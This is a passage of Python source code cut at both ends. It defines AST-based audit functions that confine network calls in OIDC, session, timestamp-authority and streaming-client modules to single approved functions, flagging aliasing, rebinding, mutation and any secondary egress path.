    oidc_source: str,
    session_source: str,
    *,
    oidc_path: str = "packages/spine/api/oidc.py",
    session_path: str = "packages/spine/api/session.py",
) -> list[str]:
    findings = scan_python_source(oidc_source, oidc_path, tree_kind="packages", forbid_test_imports=True)
    findings.extend(scan_python_source(session_source, session_path, tree_kind="packages", forbid_test_imports=True))

    try:
        oidc_tree = ast.parse(oidc_source, filename=oidc_path)
        sess_tree = ast.parse(session_source, filename=session_path)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        oidc_tree, oidc_path,
        gated_roots=frozenset({"urllib", "socket", "http", "subprocess"}),
        allowed_import_forms=frozenset({"urllib.error", "urllib.parse", "urllib.request"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )
    _check_exact_seam_imports(
        sess_tree, session_path,
        gated_roots=frozenset({"oidc", "packages.spine.api.oidc", "urllib", "socket", "http", "subprocess"}),
        allowed_import_forms=frozenset(),
        allowed_from_forms=frozenset({("packages.spine.api", ("oidc",))}),
        findings=findings,
    )

    # 1. Audit oidc.py: ONLY _fetch may invoke urllib.request.Request / _OPENER.open,
    #    and _fetch MUST call _assert_reachable(url) first; NO urllib.request.urlopen!
    fetch_fn: ast.FunctionDef | None = None
    allowed_fetch_callers = {"discover", "exchange_code", "fetch_jwks"}
    func_map: dict[str, ast.FunctionDef] = {}
    for stmt in oidc_tree.body:
        if isinstance(stmt, ast.FunctionDef):
            func_map[stmt.name] = stmt
            if stmt.name == "_fetch":
                fetch_fn = stmt

    if fetch_fn is None:
        findings.append(f"{oidc_path}: missing _fetch()")
    else:
        body_stmts = [
            s for i, s in enumerate(fetch_fn.body) if not _is_docstring_expr(s, i)
        ]
        if not (
            body_stmts
            and isinstance(body_stmts[0], ast.Expr)
            and isinstance(body_stmts[0].value, ast.Call)
            and ast.unparse(body_stmts[0].value) == "_assert_reachable(url)"
        ):
            findings.append(f"{oidc_path}: _fetch() must call _assert_reachable(url) as its first statement")

        # Verify `url` is never reassigned or shadowed (Assign, MatchAs, etc.) inside _fetch
        if "url" in _all_bound_names_in_node(ast.Module(body=fetch_fn.body, type_ignores=[])):
            findings.append(f"{oidc_path}: _fetch() must not reassign or shadow url after _assert_reachable(url)")

        fetch_nodes = set(ast.walk(fetch_fn))
        # Exact 1 `urllib.request.Request(url, ...)` and exact 1 `_OPENER.open(req, ...)` with single-use `req`
        fetch_req_calls = [
            n for n in ast.walk(fetch_fn)
            if isinstance(n, ast.Call) and ast.unparse(n.func) == "urllib.request.Request"
        ]
        fetch_open_calls = [
            n for n in ast.walk(fetch_fn)
            if isinstance(n, ast.Call) and ast.unparse(n.func) == "_OPENER.open"
        ]
        if len(fetch_req_calls) != 1 or len(fetch_open_calls) != 1:
            findings.append(f"{oidc_path}: _fetch() must contain exactly 1 Request() and 1 _OPENER.open() call")
        else:
            frc = fetch_req_calls[0]
            foc = fetch_open_calls[0]
            if not (frc.args and isinstance(frc.args[0], ast.Name) and frc.args[0].id == "url"):
                findings.append(f"{oidc_path}:L{frc.lineno}: _fetch Request arg 0 must be exact `url`")
            req_binds = [
                t.id for n in ast.walk(fetch_fn)
                if isinstance(n, ast.Assign) and n.value is frc
                for t in n.targets if isinstance(t, ast.Name)
            ]
            if (
                len(req_binds) != 1
                or not (foc.args and isinstance(foc.args[0], ast.Name) and foc.args[0].id == req_binds[0])
            ):
                findings.append(f"{oidc_path}: _fetch _OPENER.open() must pass single-use Request variable")
            else:
                req_loads = [
                    n for n in ast.walk(fetch_fn)
                    if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == req_binds[0]
                ]
                if len(req_loads) != 1 or req_loads[0] is not foc.args[0]:
                    findings.append(f"{oidc_path}: _fetch Request variable {req_binds[0]!r} must be single-use in _OPENER.open(req, ...)")
        # Exhaustively verify `_OPENER` Load references occur ONLY in `_fetch`'s `_OPENER.open(...)`
        for node in ast.walk(oidc_tree):
            if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "_OPENER":
                if node not in fetch_nodes:
                    findings.append(f"{oidc_path}:L{node.lineno}: _OPENER referenced outside _fetch()")
        # Audit EVERY `urllib.request.*` reference across oidc.py
        for node in ast.walk(oidc_tree):
            if (
                isinstance(node, ast.Attribute)
                and isinstance(node.value, ast.Attribute)
                and isinstance(node.value.value, ast.Name)
                and node.value.value.id == "urllib"
                and node.value.attr == "request"
            ):
                if node.attr == "urlopen":
                    findings.append(f"{oidc_path}:L{node.lineno}: forbidden urllib.request.urlopen")
                elif node.attr == "Request" and node not in fetch_nodes:
                    findings.append(f"{oidc_path}:L{node.lineno}: urllib.request.Request outside _fetch()")
                elif node.attr not in ("build_opener", "HTTPRedirectHandler", "Request"):
                    findings.append(f"{oidc_path}:L{node.lineno}: unallowlisted urllib.request.{node.attr}")
            if isinstance(node, ast.Call):
                fn_src = ast.unparse(node.func)
                if fn_src == "_OPENER.open" and node not in fetch_nodes:
                    findings.append(f"{oidc_path}:L{node.lineno}: _OPENER.open used outside _fetch()")
                if isinstance(node.func, ast.Name) and node.func.id == "_fetch":
                    enclosing = next(
                        (nm for nm, fn in func_map.items() if any(sub is node for sub in ast.walk(fn))),
                        None,
                    )
                    if enclosing not in allowed_fetch_callers:
                        findings.append(f"{oidc_path}:L{node.lineno}: _fetch() called from unallowlisted function {enclosing!r}")

    # 2. Audit ENTIRE session.py AST (top-level, nested defs, classes, lambdas, etc.)!
    #    Forbid aliasing `oidc`, forbid any mutating call/op on `doc`, and require every
    #    `oidc.discover`/`exchange_code`/`fetch_jwks`/`authorization_url` to pass unmodified
    #    `prov.issuer` / `doc` from `oidc.provider()` / `oidc.discover(prov.issuer)`!
    oidc_attr_value_ids: set[int] = set()
    for node in ast.walk(sess_tree):
        if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name) and node.value.id == "oidc":
            oidc_attr_value_ids.add(id(node.value))
    for node in ast.walk(sess_tree):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "oidc"
            and id(node) not in oidc_attr_value_ids
        ):
            findings.append(f"{session_path}:L{node.lineno}: forbidden aliasing/bare reference to oidc module")

    def _audit_session_scope(scope_node: ast.AST) -> None:
        prov_vars: set[str] = set()
        doc_vars: set[str] = set()
        prov_assign_counts: dict[str, int] = {}
        doc_assign_counts: dict[str, int] = {}
        # Collect only direct statements of this scope (nested defs get audited recursively too)
        for node in ast.walk(scope_node):
            if isinstance(node, ast.Assign) and isinstance(node.value, ast.Call):
                fsrc = ast.unparse(node.value.func)
                if fsrc == "oidc.provider":
                    for t in node.targets:
                        if isinstance(t, ast.Name):
                            prov_vars.add(t.id)
                            prov_assign_counts[t.id] = prov_assign_counts.get(t.id, 0) + 1
                elif fsrc == "oidc.discover":
                    for t in node.targets:
                        if isinstance(t, ast.Name):
                            doc_vars.add(t.id)
                            doc_assign_counts[t.id] = doc_assign_counts.get(t.id, 0) + 1

        # P0-4 B4.5 & B4.6: Enforce exhaustive `_count_name_bindings` on BOTH `prov` and `doc`!
        for pv, cnt in prov_assign_counts.items():
            total = _count_name_bindings(scope_node, pv)
            if total != cnt:
                findings.append(
                    f"{session_path}: OIDC provider variable {pv!r} rebound/shadowed (expected {cnt} bindings, found {total})"
                )
        for dv, cnt in doc_assign_counts.items():
            total = _count_name_bindings(scope_node, dv)
            if total != cnt:
                findings.append(
                    f"{session_path}: OIDC discovery doc variable {dv!r} rebound/shadowed (expected {cnt} bindings, found {total})"
                )

        # Exhaustive Load-context invariant on `doc_vars`: `doc` may ONLY appear in Load context as:
        #   - `doc[...]` read (Subscript Load)
        #   - `doc.get(...)` read
        #   - `args[0]` of `oidc.{exchange_code,fetch_jwks,authorization_url}`
        # This closes `dict.update(doc, ...)`, `(lambda d: d.__setitem__(...))(doc)`, aliasing, etc. in ONE rule!
        allowed_doc_load_ids: set[int] = set()
        for node in ast.walk(scope_node):
            if isinstance(node, ast.Subscript) and isinstance(node.ctx, ast.Load):
                if isinstance(node.value, ast.Name) and node.value.id in doc_vars:
                    allowed_doc_load_ids.add(id(node.value))
            elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                if (
                    isinstance(node.func.value, ast.Name)
                    and node.func.value.id in doc_vars
                    and node.func.attr == "get"
                ):
                    allowed_doc_load_ids.add(id(node.func.value))
                if (
                    isinstance(node.func.value, ast.Name)
                    and node.func.value.id == "oidc"
                    and node.func.attr in ("exchange_code", "fetch_jwks", "authorization_url")
                    and node.args
                    and isinstance(node.args[0], ast.Name)
                    and node.args[0].id in doc_vars
                ):
                    allowed_doc_load_ids.add(id(node.args[0]))

        for node in ast.walk(scope_node):
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id in doc_vars
                and id(node) not in allowed_doc_load_ids
            ):
                findings.append(
                    f"{session_path}:L{node.lineno}: forbidden non-read-only Load reference to OIDC discovery doc {node.id!r}"
                )
            if isinstance(node, ast.Assign):
                for t in node.targets:
                    if isinstance(t, ast.Attribute) and isinstance(t.value, ast.Name) and t.value.id in prov_vars:
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden attribute mutation on OIDC provider {t.value.id!r}"
                        )
                    if isinstance(t, ast.Subscript) and isinstance(t.value, ast.Name) and t.value.id in doc_vars:
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden mutation of OIDC discovery doc {t.value.id!r}"
                        )
                    if isinstance(t, ast.Name) and t.id in doc_vars and not (
                        isinstance(node.value, ast.Call) and ast.unparse(node.value.func) == "oidc.discover"
                    ):
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden rebinding of OIDC discovery doc {t.id!r}"
                        )
                    if isinstance(node.value, ast.Name) and node.value.id in doc_vars:
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden aliasing of OIDC discovery doc {node.value.id!r}"
                        )
            elif isinstance(node, ast.AugAssign) and isinstance(node.target, ast.Name) and node.target.id in doc_vars:
                findings.append(
                    f"{session_path}:L{node.lineno}: forbidden augmented mutation of OIDC discovery doc {node.target.id!r}"
                )
            elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                if isinstance(node.func.value, ast.Name) and node.func.value.id in doc_vars:
                    if node.func.attr in ("update", "setdefault", "pop", "popitem", "clear", "__setitem__"):
                        findings.append(
                            f"{session_path}:L{node.lineno}: forbidden mutating call {node.func.value.id}.{node.func.attr}()"
                        )
                if isinstance(node.func.value, ast.Name) and node.func.value.id == "oidc":
                    attr = node.func.attr
                    if attr in ("_fetch", "_OPENER"):
                        findings.append(f"{session_path}:L{node.lineno}: forbidden direct call oidc.{attr}")
                    elif attr == "discover":
                        if not (
                            len(node.args) == 1
                            and isinstance(node.args[0], ast.Attribute)
                            and isinstance(node.args[0].value, ast.Name)
                            and node.args[0].value.id in prov_vars
                            and node.args[0].attr == "issuer"
                        ):
                            findings.append(
                                f"{session_path}:L{node.lineno}: oidc.discover() must pass prov.issuer from oidc.provider()"
                            )
                    elif attr in ("exchange_code", "fetch_jwks", "authorization_url"):
                        if not (
                            node.args
                            and isinstance(node.args[0], ast.Name)
                            and node.args[0].id in doc_vars
                        ):
                            findings.append(
                                f"{session_path}:L{node.lineno}: oidc.{attr}() must pass unmodified doc from oidc.discover(prov.issuer)"
                            )

    # Audit every function/method (including nested!) AND module-level statements outside functions
    func_nodes = [
        n for n in ast.walk(sess_tree) if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))
    ]
    for fn in func_nodes:
        _audit_session_scope(fn)
    top_non_funcs = [
        st for st in sess_tree.body if not isinstance(st, (ast.FunctionDef, ast.AsyncFunctionDef))
    ]
    if top_non_funcs:
        _audit_session_scope(ast.Module(body=top_non_funcs, type_ignores=[]))
    return findings


def audit_tsa_source(source_text: str, rel_posix: str = "packages/spine/proof/tsa.py") -> list[str]:
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({"urllib", "subprocess", "socket", "http"}),
        allowed_import_forms=frozenset({"urllib.request", "subprocess"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )

    expected_authorities = (
        ("digicert", "http://timestamp.digicert.com"),
        ("sectigo", "https://timestamp.sectigo.com"),
    )
    expected_openssl_rhs = (
        "next((p for p in ('/opt/homebrew/bin/openssl',) if Path(p).exists()), None)"
        " or shutil.which('openssl') or 'openssl'"
    )
    auth_ok = False
    openssl_ok = False
    stamp_fn: ast.FunctionDef | None = None
    main_if: ast.If | None = None

    for stmt in tree.body:
        if isinstance(stmt, (ast.Assign, ast.AnnAssign)):
            tname = (
                stmt.target.id if isinstance(stmt, ast.AnnAssign) and isinstance(stmt.target, ast.Name)
                else (stmt.targets[0].id if isinstance(stmt, ast.Assign) and len(stmt.targets) == 1 and isinstance(stmt.targets[0], ast.Name) else None)
            )
            if tname == "AUTHORITIES" and stmt.value is not None:
                try:
                    val = ast.literal_eval(stmt.value)
                    if val == expected_authorities:
                        auth_ok = True
                    else:
                        findings.append(f"{rel_posix}:L{stmt.lineno}: AUTHORITIES drifted to {val!r}")
                except Exception:
                    findings.append(f"{rel_posix}:L{stmt.lineno}: AUTHORITIES must be a static literal tuple")
            elif tname == "OPENSSL" and stmt.value is not None:
                if ast.unparse(stmt.value) == expected_openssl_rhs:
                    openssl_ok = True
                else:
                    findings.append(f"{rel_posix}:L{stmt.lineno}: OPENSSL drifted to {ast.unparse(stmt.value)!r}")
        elif isinstance(stmt, ast.FunctionDef) and stmt.name == "stamp":
            stamp_fn = stmt
        elif isinstance(stmt, ast.If) and ast.unparse(stmt.test) == "__name__ == '__main__'":
            main_if = stmt

    if not auth_ok:
        findings.append(f"{rel_posix}: missing exact constant AUTHORITIES pair")
    if _count_name_bindings(tree, "AUTHORITIES") != 1:
        findings.append(f"{rel_posix}: AUTHORITIES must never be reassigned or shadowed")
    if not openssl_ok:
        findings.append(f"{rel_posix}: missing exact audited OPENSSL definition")
    openssl_bindings = _count_name_bindings(tree, "OPENSSL")
    if openssl_bindings != 1:
        findings.append(
            f"{rel_posix}: OPENSSL must never be reassigned or shadowed (found {openssl_bindings} bindings)"
        )
    if stamp_fn is None:
        findings.append(f"{rel_posix}: missing stamp() function")
        return findings

    stamp_nodes = set(ast.walk(stamp_fn))
    main_nodes = set(ast.walk(main_if)) if main_if is not None else set()
    # P0-4: `stamp` must be defined strictly once AND loaded ONLY ONCE as `stamp(endpoint, tsq, tsr)` inside `__main__`!
    if _count_name_bindings(tree, "stamp") != 1:
        findings.append(f"{rel_posix}: stamp must be defined strictly once (never shadowed)")
    allowed_stamp_load_ids: set[int] = set()
    if main_if is not None:
        for n in ast.walk(main_if):
            if (
                isinstance(n, ast.Call)
                and isinstance(n.func, ast.Name)
                and n.func.id == "stamp"
                and len(n.args) >= 1
                and isinstance(n.args[0], ast.Name)
                and n.args[0].id == "endpoint"
            ):
                allowed_stamp_load_ids.add(id(n.func))
    for n in ast.walk(tree):
        if (
            isinstance(n, ast.Name)
            and isinstance(n.ctx, ast.Load)
            and n.id == "stamp"
            and id(n) not in allowed_stamp_load_ids
        ):
            findings.append(f"{rel_posix}:L{n.lineno}: forbidden aliasing/extra call of stamp()")
    if len(allowed_stamp_load_ids) != 1:
        findings.append(f"{rel_posix}: expected exact 1 audited stamp(endpoint, ...) call in __main__")
    # P0-4 B4.7: `endpoint` must NEVER be rebound inside `__main__` (strictly 1 binding in `for name, endpoint in AUTHORITIES:`)
    # nor rebound inside `stamp()`!
    if main_if is not None:
        auth_loops = [
            n for n in ast.walk(main_if)
            if isinstance(n, ast.For)
            and isinstance(n.iter, ast.Name)
            and n.iter.id == "AUTHORITIES"
            and isinstance(n.target, ast.Tuple)
            and len(n.target.elts) == 2
            and isinstance(n.target.elts[1], ast.Name)
            and n.target.elts[1].id == "endpoint"
        ]
        if len(auth_loops) != 1 or _count_name_bindings(main_if, "endpoint") != 1:
            findings.append(
                f"{rel_posix}: __main__ must bind `endpoint` strictly once in `for name, endpoint in AUTHORITIES:`"
            )
    stamp_body_mod = ast.Module(body=stamp_fn.body, type_ignores=[])
    for pname in ("endpoint", "tsq"):
        if _count_name_bindings(stamp_body_mod, pname) != 0:
            findings.append(f"{rel_posix}: stamp() must never rebind or shadow `{pname}`")

    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "urllib":
            if node not in stamp_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: urllib referenced outside stamp()")
        if isinstance(node, ast.Call):
            fsrc = ast.unparse(node.func)
            if fsrc in ("urllib.request.Request", "urllib.request.urlopen") and node not in stamp_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: {fsrc} used outside stamp()")
            if isinstance(node.func, ast.Name) and node.func.id == "stamp":
                if node not in main_nodes:
                    findings.append(f"{rel_posix}:L{node.lineno}: stamp() called outside __main__")
                elif not (node.args and isinstance(node.args[0], ast.Name) and node.args[0].id == "endpoint"):
                    findings.append(f"{rel_posix}:L{node.lineno}: stamp() must pass endpoint from AUTHORITIES loop")

    # Verify stamp() has EXACTLY 2 `urllib` loads: 1 Request + 1 urlopen(req, timeout=...) with single-use `req`!
    req_calls = [
        n for n in ast.walk(stamp_fn)
        if isinstance(n, ast.Call) and ast.unparse(n.func) == "urllib.request.Request"
    ]
    open_calls = [
        n for n in ast.walk(stamp_fn)
        if isinstance(n, ast.Call) and ast.unparse(n.func) == "urllib.request.urlopen"
    ]
    stamp_urllib_loads = [
        n for n in ast.walk(stamp_fn)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "urllib"
    ]
    if len(req_calls) != 1 or len(open_calls) != 1 or len(stamp_urllib_loads) != 2:
        findings.append(f"{rel_posix}: stamp() must contain EXACTLY 1 Request and 1 urlopen (2 urllib loads)")
    else:
        rc, oc = req_calls[0], open_calls[0]
        if not (rc.args and isinstance(rc.args[0], ast.Name) and rc.args[0].id == "endpoint"):
            findings.append(f"{rel_posix}: stamp() Request arg 0 must be `endpoint`")
        data_kw = next((kw.value for kw in rc.keywords if kw.arg == "data"), None)
        hdr_kw = next((kw.value for kw in rc.keywords if kw.arg == "headers"), None)
        if data_kw is None or ast.unparse(data_kw) != "tsq.read_bytes()":
            findings.append(f"{rel_posix}: stamp() Request data must be tsq.read_bytes()")
        if hdr_kw is None or ast.unparse(hdr_kw) != "{'Content-Type': 'application/timestamp-query'}":
            findings.append(f"{rel_posix}: stamp() Request headers must be application/timestamp-query only")
        if not (len(oc.args) == 1 and isinstance(oc.args[0], ast.Name)):
            findings.append(f"{rel_posix}: stamp() urlopen must pass ONLY (req, timeout=...)")
        else:
            req_nm = oc.args[0].id
            req_loads = [
                n for n in ast.walk(stamp_fn)
                if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == req_nm
            ]
            if len(req_loads) != 1 or req_loads[0] is not oc.args[0]:
                findings.append(f"{rel_posix}: stamp() Request variable {req_nm!r} must be single-use in urlopen()")
            for kw in oc.keywords:
                if kw.arg != "timeout":
                    findings.append(f"{rel_posix}: stamp() unallowlisted urlopen kwarg {kw.arg!r}")

    return findings


def audit_client_source(
    source_text: str,
    rel_posix: str = "packages/spine/understand/client.py",
) -> list[str]:
    """Closed positive AST audit on `packages/spine/understand/client.py` (Finding 2e).

    Pins ALL `http.client` and `socket` references strictly to `stream_call()`
    (single `HTTPConnection`/`HTTPSConnection` with `(host, port, timeout=...)`)
    and `_Watchdog` (`socket.SHUT_RDWR`) — forbidding any secondary egress sink!
    """
    findings = scan_python_source(source_text, rel_posix, tree_kind="packages", forbid_test_imports=True)
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError:
        return findings

    _check_exact_seam_imports(
        tree, rel_posix,
        gated_roots=frozenset({"http", "socket", "urllib", "subprocess"}),
        allowed_import_forms=frozenset({"http.client", "socket"}),
        allowed_from_forms=frozenset(),
        findings=findings,
    )

    stream_fn = next(
        (n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == "stream_call"),
        None,
    )
    watchdog_cls = next(
        (n for n in tree.body if isinstance(n, ast.ClassDef) and n.name == "_Watchdog"),
        None,
    )
    if stream_fn is None or watchdog_cls is None:
        findings.append(f"{rel_posix}: missing stream_call() or _Watchdog")
        return findings

    stream_nodes = set(ast.walk(stream_fn))
    watchdog_nodes = set(ast.walk(watchdog_cls))

    # 1. Exhaustive `socket` audit: ONLY `socket.SHUT_RDWR` inside `_Watchdog`!
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "socket":
            if node not in watchdog_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: socket referenced outside _Watchdog")
        if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name) and node.value.id == "socket":
            if node.attr != "SHUT_RDWR":
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted socket.{node.attr} in client.py")

    # 2. Exhaustive `http` audit: ONLY inside `stream_call` (`HTTPSConnection`, `HTTPConnection`,
    #    `HTTPException`, `IncompleteRead`), with exact 1 connection constructed via `cls(host, port, ...)`!
    conn_refs = 0
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load) and node.id == "http":
            if node not in stream_nodes:
                findings.append(f"{rel_posix}:L{node.lineno}: http referenced outside stream_call()")
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.value, ast.Attribute)
            and isinstance(node.value.value, ast.Name)
            and node.value.value.id == "http"
            and node.value.attr == "client"
        ):
            if node.attr in ("HTTPSConnection", "HTTPConnection"):
                conn_refs += 1
            elif node.attr not in ("HTTPException", "IncompleteRead"):
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted http.client.{node.attr}")
    if conn_refs != 2:
        findings.append(
            f"{rel_posix}: stream_call() must reference HTTPSConnection + HTTPConnection exactly once each (got {conn_refs})"
        )

    # 3. Exhaustive `cls` / `host` / `port` binding & single-Load check inside `stream_call()`:
    #    `cls` must be bound strictly once as `cls = http.client.HTTPSConnection if tls else http.client.HTTPConnection`,
    #    loaded ONLY ONCE as `conn = cls(host, port, timeout=...)`, with zero rebinding/shadowing of `cls`/`host`/`port`!
    expected_cls_rhs = "http.client.HTTPSConnection if tls else http.client.HTTPConnection"
    cls_assigns = [
        n for n in ast.walk(stream_fn)
        if isinstance(n, ast.Assign)
        and len(n.targets) == 1
        and isinstance(n.targets[0], ast.Name)
        and n.targets[0].id == "cls"
        and ast.unparse(n.value) == expected_cls_rhs
    ]
    if len(cls_assigns) != 1:
        findings.append(
            f"{rel_posix}: stream_call() must bind `cls = {expected_cls_rhs}` exactly once"
        )
    else:
        cls_rhs_nodes = set(ast.walk(cls_assigns[0].value))
        for node in ast.walk(stream_fn):
            if (
                isinstance(node, ast.Attribute)
                and isinstance(node.value, ast.Attribute)
                and isinstance(node.value.value, ast.Name)
                and node.value.value.id == "http"
                and node.value.attr == "client"
                and node.attr in ("HTTPSConnection", "HTTPConnection")
                and node not in cls_rhs_nodes
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: http.client.{node.attr} used outside single `cls = ...` binding"
                )
    if _count_name_bindings(stream_fn, "cls") != 1:
        findings.append(f"{rel_posix}: stream_call() must never rebind or shadow `cls`")
    stream_body_mod = ast.Module(body=stream_fn.body, type_ignores=[])
    for param_name in ("host", "port"):
        if _count_name_bindings(stream_body_mod, param_name) != 0:
            findings.append(f"{rel_posix}: stream_call() must never rebind or shadow `{param_name}`")
    cls_loads = [
        n for n in ast.walk(stream_fn)
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "cls"
    ]
    conn_calls = [
        n for n in ast.walk(stream_fn)
        if isinstance(n, ast.Assign)
        and len(n.targets) == 1
        and isinstance(n.targets[0], ast.Name)
        and n.targets[0].id == "conn"
        and isinstance(n.value, ast.Call)
        and isinstance(n.value.func, ast.Name)
        and n.value.func.id == "cls"
        and len(n.value.args) == 2
        and isinstance(n.value.args[0], ast.Name)
        and n.value.args[0].id == "host"
        and isinstance(n.value.args[1], ast.Name)
        and n.value.args[1].id == "port"
        and all(kw.arg == "timeout" for kw in n.value.keywords)
    ]
    if len(cls_loads) != 1 or len(conn_calls) != 1 or cls_loads[0] is not conn_calls[0].value.func:
        findings.append(
            f"{rel_posix}: stream_call() must load `cls` ONLY ONCE, strictly as `conn = cls(host, port, timeout=...)`"
        )

    # 4. P0-4 B4.3: Pin `payload = json.dumps(body, allow_nan=False)`, `headers`, `body`, `path`,
    #    and exact single `conn.request("POST", path, body=payload, headers={**headers, "accept": "text/event-stream"})`!
    for param_name in ("body", "headers", "path"):
        if _count_name_bindings(stream_body_mod, param_name) != 0:
            findings.append(f"{rel_posix}: stream_call() must never rebind or shadow `{param_name}`")
    payload_assigns = [
        n for n in ast.walk(stream_fn)
        if isinstance(n, ast.Assign)
        and len(n.targets) == 1
        and isinstance(n.targets[0], ast.Name)
        and n.targets[0].id == "payload"
        and ast.unparse(n.value) == "json.dumps(body, allow_nan=False)"
    ]
    if len(payload_assigns) != 1 or _count_name_bindings(stream_fn, "payload") != 1:
        findings.append(
            f"{rel_posix}: stream_call() must bind `payload = json.dumps(body, allow_nan=False)` strictly once"
        )
    req_calls = [
        n for n in ast.walk(stream_fn)
        if isinstance(n, ast.Call)
        and isinstance(n.func, ast.Attribute)
        and isinstance(n.func.value, ast.Name)
        and n.func.value.id == "conn"
        and n.func.attr == "request"
    ]
    for node in ast.walk(tree):
        if (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Attribute)
            and node.func.attr in ("putrequest", "putheader", "endheaders", "send", "set_tunnel")
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden low-level HTTP framing/tunnel call .{node.func.attr}() in client.py"
            )
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Store)
            and (
                (isinstance(node.value, ast.Name) and node.value.id == "conn")
                or node.attr in ("host", "port")
            )
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden mutation of .{node.attr} in client.py"
            )
    # P0-A: Exhaustive Load-context & binding invariant on `conn` inside `stream_call()`
    # (allows ONLY `conn.connect()`, `conn.sock`, `conn.request(...)`, `conn.getresponse()`, `conn.close()`, `_Watchdog(conn, ...)`!)
    if _count_name_bindings(stream_fn, "conn") != 1:
        findings.append(f"{rel_posix}: stream_call() must bind `conn` strictly once")
    allowed_conn_load_ids: set[int] = set()
    for node in ast.walk(stream_fn):
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.ctx, ast.Load)
            and isinstance(node.value, ast.Name)
            and node.value.id == "conn"
            and node.attr in ("connect", "sock", "request", "getresponse", "close")
        ):
            allowed_conn_load_ids.add(id(node.value))
        elif (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Name)
            and node.func.id == "_Watchdog"
            and node.args
            and isinstance(node.args[0], ast.Name)
            and node.args[0].id == "conn"
        ):
            allowed_conn_load_ids.add(id(node.args[0]))
    for node in ast.walk(stream_fn):
        if (
            isinstance(node, ast.Name)
            and isinstance(node.ctx, ast.Load)
            and node.id == "conn"
            and id(node) not in allowed_conn_load_ids
        ):
            findings.append(
                f"{rel_posix}:L{node.lineno}: forbidden aliasing/Load reference to `conn` in stream_call()"
            )
    if len(req_calls) != 1:
        findings.append(f"{rel_posix}: stream_call() must contain exact 1 conn.request() call (got {len(req_calls)})")
    elif len(payload_assigns) == 1:
        rc = req_calls[0]
        rc_kw = {kw.arg: kw.value for kw in rc.keywords if kw.arg is not None}
        if (
            _has_star_args_or_kwargs(rc)
            or len(rc.args) != 2
            or not (isinstance(rc.args[0], ast.Constant) and rc.args[0].value == "POST")
            or not (isinstance(rc.args[1], ast.Name) and rc.args[1].id == "path")
            or set(rc_kw.keys()) != {"body", "headers"}
            or not (isinstance(rc_kw["body"], ast.Name) and rc_kw["body"].id == "payload")
            or ast.unparse(rc_kw["headers"]) != "{**headers, 'accept': 'text/event-stream'}"
        ):
            findings.append(
                f"{rel_posix}:L{rc.lineno}: conn.request() must pass exact ('POST', path, body=payload, headers={{**headers, 'accept': 'text/event-stream'}})"
            )
        else:
            # Verify `payload` loaded ONLY as `body=payload`, `body` loaded ONLY in `json.dumps(body, ...)`,
            # and `headers` loaded ONLY in `headers={**headers, 'accept': 'text/event-stream'}`!
            payload_loads = [
                n for n in ast.walk(stream_fn)
                if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "payload"
            ]
            if len(payload_loads) != 1 or payload_loads[0] is not rc_kw["body"]:
                findings.append(f"{rel_posix}: `payload` must be loaded ONLY ONCE as conn.request(body=payload)")
            body_loads = [
                n for n in ast.walk(stream_fn)
                if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "body"
            ]
            if len(body_loads) != 1 or body_loads[0] is not payload_assigns[0].value.args[0]:
                findings.append(f"{rel_posix}: `body` must be loaded ONLY ONCE inside json.dumps(body, allow_nan=False)")
            hdr_loads = [
                n for n in ast.walk(stream_fn)
                if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Load) and n.id == "headers"
            ]
            hdr_dict_nodes = set(ast.walk(rc_kw["headers"]))
            if len(hdr_loads) != 1 or hdr_loads[0] not in hdr_dict_nodes:
                findings.append(f"{rel_posix}: `headers` must be loaded ONLY ONCE inside conn.request(headers=...)")
    return findings


def audit_statespec_shards_source(
    source_text: str,
    rel_posix: str = "evals/statespec_shards.py",
) -> list[str]:
    """Audit `evals/statespec_shards.py::run_shard` `command` bindings (Finding 3a)."""
    findings: list[str] = []
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError as exc:
        return [f"{rel_posix}: syntax error ({exc})"]

